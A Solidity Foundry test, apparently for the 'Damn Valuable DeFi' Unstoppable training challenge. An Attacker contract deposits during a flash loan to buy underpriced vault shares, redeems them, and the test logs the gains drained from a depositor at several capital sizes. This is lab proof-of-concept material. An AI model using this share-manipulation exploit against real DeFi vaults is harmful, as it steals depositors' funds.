// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {UnstoppableVault} from "../../src/unstoppable/UnstoppableVault.sol";
import {IERC3156FlashBorrower} from
    "@openzeppelin/contracts/interfaces/IERC3156.sol";

contract Attacker is IERC3156FlashBorrower {
    UnstoppableVault vault;
    DamnValuableToken token;

    constructor(UnstoppableVault v, DamnValuableToken t) {
        vault = v; token = t;
    }

    function attack() external {
        // borrow just under half of the vault: that loan is free
        uint256 borrow = token.balanceOf(address(vault)) / 2 - 1;
        vault.flashLoan(this, address(token), borrow, "");
        // the loan is back: cash in every share we got
        vault.redeem(vault.balanceOf(address(this)),
                     address(this), address(this));
    }

    function onFlashLoan(address, address, uint256 amount,
                         uint256 fee, bytes calldata)
        external returns (bytes32)
    {
        // our own tokens, not the borrowed ones
        uint256 own = token.balanceOf(address(this)) - amount;
        // deposit while half the vault is out: shares are cheap
        token.approve(address(vault), own);
        vault.deposit(own, address(this));
        // let the vault pull the loan back
        token.approve(address(vault), amount + fee);
        return keccak256("IERC3156FlashBorrower.onFlashLoan");
    }
}
contract DepositInLoan is Test {
    function steal(uint256 capital) internal {
        DamnValuableToken token = new DamnValuableToken();
        UnstoppableVault vault =
            new UnstoppableVault(token, address(this), address(this));
        token.approve(address(vault), 1_000_000e18);
        vault.deposit(1_000_000e18, address(this));   // the depositor
        Attacker attacker = new Attacker(vault, token);
        token.transfer(address(attacker), capital * 1e18);
        attacker.attack();
        console.log("attacker had", capital, "now has",
                    token.balanceOf(address(attacker)) / 1e18);
        uint256 mine = vault.balanceOf(address(this));
        console.log("  the depositor can take",
                    vault.previewRedeem(mine) / 1e18);
    }

    function test_depositDuringLoan() public {
        steal(10);
        steal(1_000);
        steal(100_000);
        steal(500_000);
    }
}
